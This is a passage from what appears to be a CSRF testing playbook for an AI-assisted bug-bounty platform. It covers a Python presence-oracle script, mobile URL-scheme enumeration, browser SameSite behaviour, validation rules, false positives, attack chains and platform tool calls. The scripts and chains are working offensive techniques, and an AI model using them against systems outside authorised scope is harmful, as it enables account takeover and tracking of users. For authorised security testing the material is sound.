        print(t[:12], "not hex, len", len(t))
'
```

A token that is a Unix timestamp, a counter or a short random string is predictable enough to
test with a generated value. Also request a token with a different `User-Agent`, a different
path and a different session and compare: a token that is identical across those is not a
secret.

## Test 16: State-changing GET with third-party feedback

A GET that changes state and reports the effect to another party is a deanonymization or
presence oracle, not just a CSRF quirk. The delivery is a top-level navigation, so Lax cookies
are sent.

```bash
cat > /tmp/csrf/feedback_oracle.py <<'PY'
#!/usr/bin/env python3
# feedback_oracle.py VICTIM_COOKIE ATTACKER_COOKIE TRIGGER_URL OBSERVE_URL NEEDLE
import sys, time, urllib.error, urllib.request

def get(url, cookie):
    req = urllib.request.Request(url, headers={"Cookie": cookie})
    try:
        return urllib.request.urlopen(req, timeout=15).read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.read().decode("utf-8", "replace")

victim, attacker, trigger, observe, needle = sys.argv[1:6]
print("before:", needle in get(observe, attacker))
get(trigger, victim)          # the top-level GET the attacker would force the victim to visit
time.sleep(3)
print("after:", needle in get(observe, attacker))
PY

python3 /tmp/csrf/feedback_oracle.py "session=$VICTIM_SESSION" "session=$ATTACKER_SESSION" \
  "$TARGET/account/view?item=1" "$TARGET/api/presence?user=victim" "online"
```

The trigger request is exactly what a top-level navigation sends; confirm with the browser that
the Lax cookie rides along. If `after` flips, the GET is a state change visible to a third party.
Audit every GET with side effects: read receipts, presence, view counters, cache warming, email
verification links.

## Special contexts

**Mobile and SPA**
- Deep links and embedded WebViews may auto-send cookies; trigger actions via crafted intents or
  links. Enumerate custom schemes before claiming, then confirm by opening the link on the
  tester's device.

```bash
# iOS: the URL schemes live in Info.plist under CFBundleURLTypes.
python3 - <<'PY'
import plistlib, sys
data = plistlib.load(open(sys.argv[1] if len(sys.argv) > 1 else 'Info.plist', 'rb'))
def walk(node):
    if isinstance(node, dict):
        for key, value in node.items():
            if key in ('CFBundleURLSchemes', 'CFBundleURLName'):
                print(key, value)
            walk(value)
    elif isinstance(node, list):
        for value in node:
            walk(value)
walk(data)
PY

# Android: the manifest is binary XML, so scan the string pool for scheme-shaped literals.
python3 - <<'PY'
import re, zipfile
data = zipfile.ZipFile('app.apk').read('AndroidManifest.xml')
for match in sorted(set(re.findall(rb'[A-Za-z][A-Za-z0-9+.-]{1,30}://', data))):
    print('scheme candidate:', match.decode(errors='replace'))
PY
```

  A candidate such as `myapp://action?param=value` is then opened on the device; a state change
  with no token and no origin check is the finding.
- SPAs that rely solely on bearer tokens are less CSRF-prone, but hybrid apps mixing cookies and
  APIs can still be vulnerable. Enumerate both storage models.
- WebViews that load third-party pages inherit the app's cookie jar; an in-app browser without
  SameSite enforcement widens the delivery surface.

**Integrations**
- Webhooks and back-office tools sometimes expose state-changing GETs intended for staff.
  Confirm CSRF defenses there too; internal tools often skip them because "only employees use
  it", while an employee's browser visits any page.

## Browser behavior

| Browser | Default for a cookie with no SameSite | Implicit-Lax POST exception | Notable behavior |
|---|---|---|---|
| Chrome and Edge (Chromium) | Lax | Yes, about 2 minutes after the cookie is set | The 2-minute window is the only cross-site POST path for a fresh implicit-Lax cookie |
| Firefox | Lax since 103 | No | Stricter than Chromium for the implicit-Lax case |
| Safari | Own policy; third-party cookies blocked by ITP | No | Partitioned cookies need Secure and Partitioned; ITP state changes delivery |
| Mobile WebView | Varies by app and OS version | Varies | In-app browsers may not enforce SameSite or may share the app cookie jar |

Test delivery in at least two browsers or contexts when the finding depends on the cookie
attribute. The report must state the browser and version, not "modern browsers".

## Validation

1. A cross-origin page (file, local server or hosted page) that performs the action with no user
   interaction beyond the visit; include the exact HTML and the request it generates.
2. The captured pair from the same account and session, differing only in the guard or origin:
   the legitimate request accepted, the forged one accepted without the guard.
3. A state delta read back from the server: before and after for the victim, and a second
   principal when the action changes data that principal owns.
4. The delivery condition named exactly: cookie attribute, browser, navigation type, and the
   HAR or recorded row showing the browser sent the request with the cookie and the forged
   Origin or no Origin.
5. If a defense exists, the exact condition that bypasses it: method, content type, override
   header, token name, cookie scope or redirect hop.
6. No step-up, re-auth or confirmation left in the path. If one exists, the CSRF is not proven
   and the finding is a hardening note.

## False positives

- A token that is validated and required, with Origin/Referer enforcement that rejects forged
  values, is not CSRF. Do not report a "missing SameSite" alone.
- Bearer-only APIs and requests that require a custom header from JavaScript are not CSRF. A
  header the browser cannot set without a preflight may be a defense; verify it is enforced.
- A `SameSite=Strict` endpoint with no same-site hop and no GET state change is not deliverable
  from a cross-site page; do not report the endpoint as CSRFable.
- Idempotent, read-only or purely cosmetic effects are not state changes. "It returns 200" is
  not a finding.
- An action that requires the victim's password, OTP or a step-up at the time of the request is
  not CSRF. The attacker does not hold those.
- A curl request with no Origin proves nothing about browser delivery; curl can send anything.
  The claim needs the browser condition, or a form POST plus cookie state that guarantees it.
- A double-submit mismatch bypass with no cookie-injection route is a hardening gap, not an
  exploit. Report it as such or find the injection primitive first.
- Logout CSRF alone is usually low impact; report the login-CSRF or session-swap chain, or file
  it as a note.
- Token reuse within a session is normal in many frameworks. It is a finding only when an
  attacker-obtainable token is accepted in another principal's session.
- Your own account's state change is not cross-account impact. Use the second account before
  claiming data exposure.
- A permissive CORS policy on a media endpoint without a demonstrated read is a CORS finding,
  not CSRF impact. Keep the two findings distinct.

## Chain to impact

| Chain | Steps | Severity shape |
|---|---|---|
| CSRF to state change | Cross-site page changes the victim's email, password, MFA or recovery settings | High; account takeover with the reset flow |
| CSRF plus IDOR | Forge an action on another user's object once the identifier is known | High to critical |
| CSRF plus clickjacking | A blocked iframe does not close the decision; the same endpoint is a cross-site write | Medium to high |
| CSRF to OAuth app access | Force consent to the attacker's client with the sensitive scopes; the app keeps API access | High |
| CSRF plus OAuth mix-up | Force the victim's session to bind to an unintended client or identity provider, then use the mis-binding | High |
| Login CSRF to data exposure | Swap the victim into the attacker's session, then collect the data the victim enters there | Medium to high |
| Logout CSRF to login CSRF | Clear the anti-CSRF state, then bind the victim to the attacker's account | Medium to high |
| CSRF plus stored XSS | The forced profile update stores the XSS payload; the admin view executes it | High |
| CSRF to privilege escalation | Force an admin to add the attacker as admin or rotate a key to the attacker's value | Critical |
| CSRF plus cookie toss | Sibling origin sets the parent-domain CSRF cookie and the matching field | High when a sibling is attacker-influenced |
| CSRF plus permissive CORS | Forge the write, then read the response or a media artifact cross-origin | High; PII exposure |
| CSWSH | Cross-site socket with the victim cookie; read frames, act as the victim | High |
| State-changing GET plus feedback | Force a top-level GET; observe presence, read receipt or view state as a third party | Low to medium; privacy impact |

Cross-account chains are named explicitly because CSRF alone often looks medium. A forced
credential change is account takeover; a forced OAuth consent is persistent access; a forced
admin action is critical.

## Evidence bar

The recorder's minimum for a CSRF finding:

- The endpoint, method, parameter set and the guard that is supposed to protect it.
- The baseline request and the forged request, raw, from the same session, plus the state delta
  each produced. The forged variant must be accepted, not just sent.
- The delivery artifact: PoC HTML or the browser request from a HAR or recorded row, showing the
  cookie and the absent or foreign Origin. A curl-only claim does not satisfy this.
- The cookie condition that decides the class: name, `SameSite` value, `Secure`, prefixes,
  `Domain`, browser and version, navigation type.
- The state proof read from the server with the victim session (and the second principal's
  identifier when the action is cross-account).
- The exact bypass condition when a guard exists: which value, method, content type or override
  made it pass.
- If the action is chained, the postcondition at each hop and the impact it reaches, not the
  intermediate 200.

Rejected as evidence: a request missing the token that returns 200 with no state change; a token
you cannot see validated; "SameSite is not set" alone; a CORS header with no read; your own
account's mutation; screenshots of a UI without the request; and any claim of a browser
delivery you did not perform. No cookie values, tokens or passwords in the report: hash or
truncate them.

## Platform execution path

1. `chain-building` with `vulnclass="csrf"` before the first request, for the chain skeleton
   and the proof bar this class expects; use `family="vulnerabilities"` or `text` when the name
   does not resolve.
2. `program_intel` with `action="scope"`, `platform` and `handle` to confirm the host and the
   class are in scope and payable; `action="detail"` when the policy bounds testing of account
   or OAuth flows.
3. `obsidra_test_account` with `action="plan"` and `host` (or `signup_url`) to validate the
   registration path; `role` for the account purpose; `action="register"` with `max_accounts=2`
   for the victim and attacker principals; `action="list"` for ids and roles; `action="reveal"`
   with `reveal=true` only when a login needs the credential; `action="email_check"` with
   `subject_contains`, `link_regex` or `otp_regex` to read reset and MFA mail; `action="delete"`
   at the end of the engagement.
4. `traffic_search` with `host`, `contains` and `body_contains="csrf"` (limit at most 10, page
   with `page`) to locate the mutation, the token, the Set-Cookie pair and every replay attempt;
   `traffic_get` with the row `id` for the raw pair; `traffic_blob` with the `hash` when a pair
   was truncated.
5. `browser_session` with `action="open"` then `action="navigate"` and the lease id for the
   in-scope session; `action="audit_identity"` and `action="checkpoint"` around a login;
   `action="screenshot"` for protected evidence; `action="har"` with the HAR captured from the
   tester's browser during cross-site delivery, because the browser asset gate will not load an
   off-scope attacker origin. Imported rows are then evidence through `traffic_search`.
6. `js_pipeline` for route, endpoint and parameter harvesting from the JS bundles;
   `recon_run` (wayback or commoncrawl) to find retired state-changing GETs and legacy forms
   that the current UI no longer calls.
7. `insert_assets` with one `endpoint` asset per action: `url`, `method`, and `params` shaped as
   `{location: "body"|"query"|"header", name, value, type}`. Add the service or app row when the
   host is new to the task.
8. `record_fact` once per verdict: `summary` is the conclusion, `detail` carries the endpoint,
   the guard and the delivery condition, `evidence` is the one line with status, size and body
   hash for baseline and forged, `confidence` is `observed` or `inferred`, and `facts[]` batches
   the matrix rows when they belong together.
9. `report_finding` with `vulnclass="csrf"`, a `name` that is class plus endpoint within 96
   characters, `severity`, `summary`, `evidence` (the pair, the state delta and the delivery
   artifact), `description` (root cause in deliverable prose, no tool narration), `impact` (the
   state changed and whose it is), `remediation`, `asset_ids`, `intent_id`, and `traffic_refs`
   with roles `baseline`, `proof`, `verification` and `supporting`.
10. `bind_finding_traffic` with the standalone `finding_id` returned by `report_finding` and the
    verified `traffic_refs`, then `get_finding_traffic` and `update_finding_report` with the
    `evidence_version` actually read; `list_findings` or `list_task_findings` first to confirm
    the root cause is not already reported under another route or verb; `honeypot_check` before
    a long registration or lockout-prone loop; `update_finding_escalation` and
    `confirm_finding_escalation` when a chained class raises the impact.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `synack-001` | OAuth consent forged by cross-site POST; a parameter named like a CSRF token (`canary`) accepted with a junk value; the prerequisite session cookie set by the authorize page before consent; test the uncommon auth path and the token name against behaviour, not its name. |
| `vendor-011` | Parent-domain cookie tossing hijacks session or OAuth state; SameSite does not help across sibling subdomains; server-side cookie precedence decides the win; a validated anti-CSRF token mismatch can block the naive exploit, and `__Host-`/`__Secure-` prefixes defeat the toss. |
| `vendor-024` | Cross-site WebSocket hijacking: the handshake carries cookies, node `ws` does not validate Origin by default, browser mitigations narrow but do not close the class, behaviour differs by browser, and impact requires reading responses. |
| `synack-063` | Script on an attacker-influenced sibling subdomain sets a parent-domain cookie; that cookie scope is the primitive that turns a sibling origin into control over the parent's auth state; HttpOnly needs a different route. |

## Pro tips

1. Prefer preflightless vectors: form-encoded, multipart, text/plain and top-level GET.
2. Test login/logout, OAuth connect/disconnect and account linking before deeper routes.
3. Validate Origin and Referer behavior explicitly; do not assume a framework enforces them.
4. Toggle SameSite and observe navigation versus fetch; the same endpoint behaves differently.
5. For GraphQL, try GET queries and persisted queries that carry mutations.
6. Always try method overrides and parser differentials after a token conversion fails.
7. Combine with clickjacking when a visual confirmation blocks the direct CSRF; the endpoint is
   still the same decision.
8. Test tokens removed entirely before bypass tricks; many implementations do not validate when
   the parameter is absent.
9. Check the implicit-Lax window after a login or OAuth callback; the new cookie is usable for a
   top-level cross-site POST for about 2 minutes in Chrome.
10. Multipart is a simple content type that reaches different server code paths; test it even
    when the app always sends JSON.
11. `navigator.sendBeacon()` sends a POST that survives page navigation, useful for a
    fire-and-forget write from a page the victim is leaving.
12. Cookie-authed media endpoints (`/avatar`, `/thumbnail`, `/profile-photo`) loaded cross-origin
    are silent PII extraction when they answer CORS: re-capture the content through a canvas or
    MediaRecorder from the attacker page. Without CORS the canvas is tainted; keep the write.
13. Mobile deeplink CSRF: enumerate custom URL schemes in `AndroidManifest.xml` and
    `Info.plist`, then try `myapp://action?param=value` on the tester's device; app actions often
    have no CSRF token because the developer assumed only the app can reach them.
14. Self-XSS on a shared parent domain plus a cookie-based CSRF token is a full double-submit
    bypass: the XSS subdomain tosses the parent-domain CSRF cookie and the matching field.
15. State changes on GET plus rich feedback to a non-victim are deanonymization primitives; audit
    every GET endpoint with side effects (presence, read receipts, view counters, verification
    links) for a third-party oracle.

## Summary

CSRF is eliminated only when a state change requires a secret the attacker cannot supply and the
server verifies the caller's origin. Tokens and origin checks must hold across methods, content
types and transports, and the cookie attributes decide delivery. The finding is the accepted
forged request plus the state it changed, not the missing header.
